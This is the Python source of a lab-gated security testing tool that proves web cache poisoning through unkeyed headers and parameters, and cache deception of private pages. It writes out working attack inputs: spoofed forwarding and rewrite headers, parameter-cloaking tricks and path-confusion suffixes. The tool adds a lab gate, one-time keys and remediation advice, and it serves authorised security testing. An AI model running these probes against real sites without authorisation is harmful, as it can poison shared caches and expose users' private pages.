"""[EXPLOIT: lab-only] cache-key-prober — does a cache in front of ONE page
store answers that were changed by an input it does not key? (CWE-349,
CWE-524)

Gate (core/lab_gate.py, before the first request): env LAB=1; a
non-loopback target also needs LAB_REMOTE_ACK=<written authorisation>.

Other visitors stay unaffected: every request carries a one-time query
parameter, so only this run's own cache entries are touched.

Niche vs existing code: cache_poison_clue_check and header_reflection_matrix
report reflection; exploit_playbooks `cache-poison` proves one header.
Reflection alone is not poisoning. This skill proves the stored answer, for
14 headers, 5 parameters, two parameter parsing tricks and, optionally,
cache deception of a private page.

Method:
  1. Request the page twice. No sign of a cache -> stop, no claim.
  2. Send one input with a random canary. If the answer changes, request
     the same cache key again WITHOUT that input. When the change is still
     there, the cache served it: proof, repeated on a second key.
  3. --private-request FILE --private-marker TEXT: open your OWN private
     page through static-looking paths (/x.css, ;x.css, %2Fx.css ...), then
     request the same path without a session. The marker in that answer
     proves deception. The marker must be invisible without a session.

Exit: 0 report written; 2 refused / input error.
"""
from __future__ import annotations

import argparse
import re
import secrets
import sys
import time
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from http_probe import BudgetExceeded, Probe, parse_raw_request  # noqa: E402
import lab_gate  # noqa: E402

TOOL = "cache-key-prober"
SCHEMA = "secai.cache-key-prober/1"
KEY = "secaicb"
BUDGET = 90
HIT_HEADERS = ("x-cache", "cf-cache-status", "x-cache-status", "x-proxy-cache", "x-vercel-cache", "x-drupal-cache",
               "x-varnish-cache", "cdn-cache", "x-nginx-cache", "cache-status")
HOST = "{c}.secai-cache.example"
HEADERS = (("X-Forwarded-Host", HOST), ("X-Host", HOST), ("X-Forwarded-Server", HOST), ("X-Forwarded-Scheme", "http"),
           ("X-Forwarded-Proto", "http"), ("X-Forwarded-Port", "1"), ("X-Forwarded-Prefix", "/{c}"),
           ("X-Original-URL", "/{c}"), ("X-Rewrite-URL", "/{c}"), ("Referer", "https://" + HOST + "/"),
           ("User-Agent", "secai {c}"), ("Accept-Language", "{c}"), ("Cookie", "secai={c}"), ("Origin", "https://" + HOST))
PARAMS = ("utm_content", "utm_source", "fbclid", "gclid", "callback")
STATIC = ("/{c}.css", ";{c}.css", "%2F{c}.css", "%3B{c}.css", "%3F{c}.css", "%23{c}.css", "%00{c}.css", "%0A{c}.css",
          "%5C{c}.css", "/..%2F{c}.css")
SESSION = ("cookie", "authorization")


def is_hit(r: dict) -> bool:
    h = r["headers"]
    if any("hit" in h.get(k, "").lower() for k in HIT_HEADERS):
        return True
    return any(h.get(k, "").strip().isdigit() and int(h[k]) > 0 for k in ("age", "x-cache-hits"))


def _has(r: dict, canary: str) -> bool:
    return canary in r["body"] or canary in r["headers"].get("location", "")


class Prober:
    def __init__(self, url: str, probe: Probe):
        self.parts, self.probe, self.base = urllib.parse.urlsplit(url), probe, None

    def get(self, key: str, extra: str = "", headers: "dict | None" = None, body: "bytes | None" = None) -> dict:
        q = "&".join(x for x in (self.parts.query, f"{KEY}={key}", extra) if x)
        return self.probe.send(urllib.parse.urlunsplit(self.parts._replace(query=q, fragment="")), "GET", headers, body)

    def cached(self) -> bool:
        k = secrets.token_hex(6)
        a = self.base = self.get(k)
        b = self.get(k)
        if a["status"] is None or b["status"] is None:
            return False
        if is_hit(b):
            return True
        if any(h in b["headers"] for h in HIT_HEADERS):
            return False
        time.sleep(1.1)  # no cache header at all: a stored answer keeps its old Date
        c = self.get(k)
        return bool(a["headers"].get("date")) and c["headers"].get("date") == a["headers"]["date"]

    def stored(self, name: str, extra="", clean="", headers=None, body=None) -> "dict | None":
        """Changed by the input, and still changed for a clean request on the same key (twice)."""
        found = None
        for _ in range(2):
            k, c = secrets.token_hex(6), "c" + secrets.token_hex(6)
            h = {n: v.format(c=c) for n, v in (headers or {}).items()}
            first = self.get(k, extra.format(c=c), h, body.replace(b"{c}", c.encode()) if body else None)
            broke = first["status"] is not None and first["status"] != self.base["status"]
            if not (_has(first, c) or broke):
                return None
            after = self.get(k, clean)
            if not (_has(after, c) or (broke and after["status"] == first["status"])):
                return None
            where = "the host of a loaded resource or link" if re.search(
                r"(?:src|href|action)=[\"']?(?:https?:)?//" + c, after["body"]) else \
                "the response body" if c in after["body"] else "the redirect target" if _has(after, c) else \
                f"the status ({after['status']} instead of {self.base['status']})"
            found = {"name": name, "where": where, "request": first["request"], "after": after}
        return found


def audit(url: str, obs: dict) -> tuple[list[dict], dict]:
    """Pure: {reachable, cached, poisoned: [..], deception: [..]} -> (rows, meta)."""
    meta = {"url": url, "schema": SCHEMA, "cached": obs["cached"], "poisoned": [p["name"] for p in obs["poisoned"]],
            "deception": [d["path"] for d in obs["deception"]], "private_note": obs.get("private_note", "")}
    common = {"tool": TOOL, "target_url": url, "lab_only": True, "status": "confirmed"}
    rows = []
    for p in obs["poisoned"]:
        strong = "resource" in p["where"] or "redirect" in p["where"]
        rows.append(make_finding(
            **common, title=f"Cache stores an answer changed by {p['name']} on {url}", param=p["name"],
            severity="high" if strong else "medium", cwe="CWE-349",
            description=f"{p['name']} changes {p['where']}, but the cache does not include it in the key. A later request "
                        "without that input received the changed answer. Shown on two separate one-time keys.",
            recommendation="Remove the input at the edge, or add it to the cache key, or do not cache answers that depend on it.",
            request=p["request"], response=f"HTTP {p['after']['status']}\n{p['after']['body'][:300]}",
            poc=f"1. {p['request']}\n2. the same URL without the input", evidence_kind="differential", verdict=3,
            confidence=1.0, extra={"category": "PROVEN", "safety_class": "active-probe"}))
    if obs["deception"]:
        d = obs["deception"][0]
        rows.append(make_finding(
            **common, title=f"Private page can be stored in the public cache via {d['label']}", severity="high", cwe="CWE-524",
            description="Opening the private page through a static-looking path stored it in the shared cache; a request "
                        "without a session received the private marker. Working paths: " + ", ".join(meta["deception"]),
            recommendation="Send Cache-Control: no-store on private pages, let the cache follow it, and answer unknown "
                           "path suffixes with 404.",
            request=d["request"], response=d["response"], poc=d["request"], evidence_kind="differential", verdict=3,
            confidence=1.0, extra={"category": "PROVEN", "safety_class": "active-probe"}))
    if not rows:
        why = ("The host did not answer; this is unknown, not clean." if not obs["reachable"] else
               "This page is not cached, so nothing could be stored. Other pages may be." if not obs["cached"] else
               "The page is cached, and no tested input changed a stored answer.")
        common["status"] = "confirmed" if obs["reachable"] else "unconfirmed"
        rows.append(make_finding(
            **common, title=f"No cache poisoning shown on {url}", severity="info", description=why,
            evidence_kind="request-response", finding_class="posture", verdict=0, confidence=1.0,
            extra={"category": "CLEAR" if obs["reachable"] else "MISC"}))
    return rows, meta


def main(argv: "list[str] | None" = None) -> int:
    ap = argparse.ArgumentParser(description="[EXPLOIT: lab-only] cache-key-prober: unkeyed inputs and cache deception, "
                                             "on one-time cache keys. Requires env LAB=1.")
    ap.add_argument("--url", required=True, help="a cacheable page")
    ap.add_argument("--reflected-param", help="a query parameter the page reflects (for the parser tricks)")
    ap.add_argument("--private-request", help="raw GET request for your own private page")
    ap.add_argument("--private-marker", default="", help="text only your logged-in page shows")
    ap.add_argument("--scheme", choices=["https", "http"], default="https", help="scheme of --private-request")
    ap.add_argument("--out", default="cache_key_prober.json")
    args = ap.parse_args(argv)
    refused, gate = lab_gate.check(args.url, TOOL)
    if refused is not None:
        return refused
    private = None
    if args.private_request:
        try:
            private = parse_raw_request(Path(args.private_request).read_text(encoding="utf-8", errors="replace"), args.scheme)
        except (OSError, ValueError) as exc:
            print(f"[{TOOL}] input error: {exc}", file=sys.stderr)
            return 2
        if private["method"] != "GET" or not args.private_marker:
            print(f"[{TOOL}] input error: --private-request must be a GET and needs --private-marker", file=sys.stderr)
            return 2
        refused, _ = lab_gate.check(private["url"], TOOL)
        if refused is not None:
            return refused
    probe = Probe(BUDGET, user_agent="secai-cache-lab")
    pr = Prober(args.url, probe)
    obs = {"cached": pr.cached(), "poisoned": [], "deception": []}
    obs["reachable"] = pr.base["status"] is not None
    try:
        if obs["cached"]:
            for name, value in HEADERS:
                obs["poisoned"].append(pr.stored(f"header:{name}", headers={name: value}))
            for p in PARAMS:
                obs["poisoned"].append(pr.stored(f"query:{p}", extra=p + "={c}"))
            if args.reflected_param:
                n = args.reflected_param
                obs["poisoned"].append(pr.stored("parameter-cloaking", extra=f"{n}=ok&utm_content=1;{n}={{c}}", clean=f"{n}=ok"))
                obs["poisoned"].append(pr.stored("get-body", extra=f"{n}=ok", clean=f"{n}=ok", body=f"{n}={{c}}".encode(),
                                                 headers={"Content-Type": "application/x-www-form-urlencoded"}))
        if private:
            anon = {k: v for k, v in private["headers"].items() if k.lower() not in SESSION}
            mark = args.private_marker
            path, _, query = private["url"].partition("?")
            if mark in probe.send(private["url"], headers=anon)["body"]:
                obs["private_note"] = "the marker is visible without a session; choose private text"
            elif mark not in probe.send(private["url"], headers=private["headers"])["body"]:
                obs["private_note"] = "the marker is not on the private page; the session may have ended"
            else:
                for s in STATIC:
                    u = path + s.format(c="s" + secrets.token_hex(6)) + (f"?{query}" if query else "")
                    r = probe.send(u, headers=private["headers"])
                    if mark not in r["body"]:
                        continue
                    r = probe.send(u, headers=anon)
                    if mark in r["body"]:
                        obs["deception"].append({"path": u, "label": s.format(c="x"), "request": r["request"],
                                                 "response": f"HTTP {r['status']}\n{r['body'][:200]}"})
    except BudgetExceeded:
        pass
    obs["poisoned"] = [p for p in obs["poisoned"] if p]
    rows, meta = audit(args.url, obs)
    meta.update(gate)
    meta.update({"requests": probe.sent, "safety_class": "active-probe", "tier": "exploit-lab", "lab_only": True})
    write_findings(args.out, rows, meta)
    print(f"{TOOL}: cached={meta['cached']} poisoned={meta['poisoned']} deception={len(meta['deception'])} "
          f"({probe.sent} requests) -> {args.out}")
    if meta["private_note"]:
        print(f"note: deception was not tested: {meta['private_note']}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
